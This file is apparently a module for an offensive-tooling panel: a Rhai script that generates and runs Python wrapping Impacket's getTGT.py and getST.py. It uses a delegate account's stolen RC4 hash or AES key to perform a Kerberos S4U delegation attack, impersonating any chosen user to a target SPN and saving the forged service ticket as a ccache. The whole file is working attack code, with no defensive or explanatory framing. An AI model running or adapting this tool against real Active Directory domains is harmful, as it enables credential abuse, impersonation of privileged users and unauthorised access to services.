// kerb_getst.rhai - S4U via getST.py; extra flags as csv k=v or flag.
// args: panel domain delegate_user delegate_secret(rc4:|aes256:) impersonate spn kdc [extra]
// delegate TGT staged in a private ccache (KRB5CCNAME is never the stage file).

let venv = "./data/ad_bridge";
let domain = args[1];
let duser = args[2];
let dsecret = args[3];
let impuser = args[4];
let spn = args[5];
let kdc = args[6];
let extra = "";
if args.len() > 7 { extra = args[7]; }
if domain == "" || duser == "" || dsecret == "" || impuser == "" || spn == "" || kdc == "" {
    return "ERROR usage: kerb_getst panel domain delegate_user delegate_secret impersonate spn kdc [extra_flags_csv]";
}
let b64_venv = internal_base64_encode(venv);
let b64_domain = internal_base64_encode(domain);
let b64_duser = internal_base64_encode(duser);
let b64_dsecret = internal_base64_encode(dsecret);
let b64_impuser = internal_base64_encode(impuser);
let b64_spn = internal_base64_encode(spn);
let b64_kdc = internal_base64_encode(kdc);
let b64_extra = internal_base64_encode(extra);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import sys, os, glob, subprocess\nvenv, domain, duser, dsecret, impuser, spn, kdc, extra = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_domain + "\")" + ", " + "_b64d(\"" + b64_duser + "\")" + ", " + "_b64d(\"" + b64_dsecret + "\")" + ", " + "_b64d(\"" + b64_impuser + "\")" + ", " + "_b64d(\"" + b64_spn + "\")" + ", " + "_b64d(\"" + b64_kdc + "\")" + ", " + "_b64d(\"" + b64_extra + "\")" + "\nex = glob.glob(os.path.join(venv, 'bin', 'getST.py'))\ngt = glob.glob(os.path.join(venv, 'bin', 'getTGT.py'))\nif not ex or not gt:\n    print('GETST_ERR impacket examples missing - run ad_bridge_setup'); sys.exit(0)\nstage = os.path.join(venv, '_delegate_stage.ccache')\nenv = dict(os.environ); env['KRB5CCNAME'] = stage\nauth = domain + '/' + duser\ncmd = [sys.executable, gt[0], auth, '-dc-ip', kdc]\nif dsecret.startswith('rc4:'):\n    cmd += ['-hashes', ':' + dsecret[4:]]\nelse:\n    cmd += ['-aesKey', dsecret.split(':', 1)[1]]\nr = subprocess.run(cmd, capture_output=True, text=True, env=env, timeout=120)\nif not os.path.exists(stage):\n    tail = (r.stderr or r.stdout or '').strip().splitlines()\n    print('GETST_ERR delegate TGT failed: ' + (tail[-1] if tail else '')); sys.exit(0)\ncmd = [sys.executable, ex[0], auth, '-k', '-no-pass', '-dc-ip', kdc, '-spn', spn, '-impersonate', impuser]\nfor kv in [x for x in extra.split(',') if x]:\n    if '=' in kv:\n        k, v = kv.split('=', 1)\n        cmd += ['-' + k, v]\n    else:\n        cmd += ['-' + kv]\nr = subprocess.run(cmd, capture_output=True, text=True, env=env, timeout=120)\nimport shutil\nproduced = None\ncands = sorted(glob.glob('*.ccache'), key=os.path.getmtime, reverse=True)\nif cands:\n    dest = os.path.join(venv, impuser + '.ccache')\n    try:\n        shutil.move(cands[0], dest)\n        produced = dest\n    except Exception:\n        produced = os.path.abspath(cands[0])\nif produced and os.path.exists(produced):\n    print('GETST_OK ccache=' + produced)\nelse:\n    tail = (r.stderr or r.stdout or '').strip().splitlines()\n    print('GETST_ERR ' + (tail[-1] if tail else 'no ticket produced')[:300])\n";
return internal_python_in_venv(venv, code);
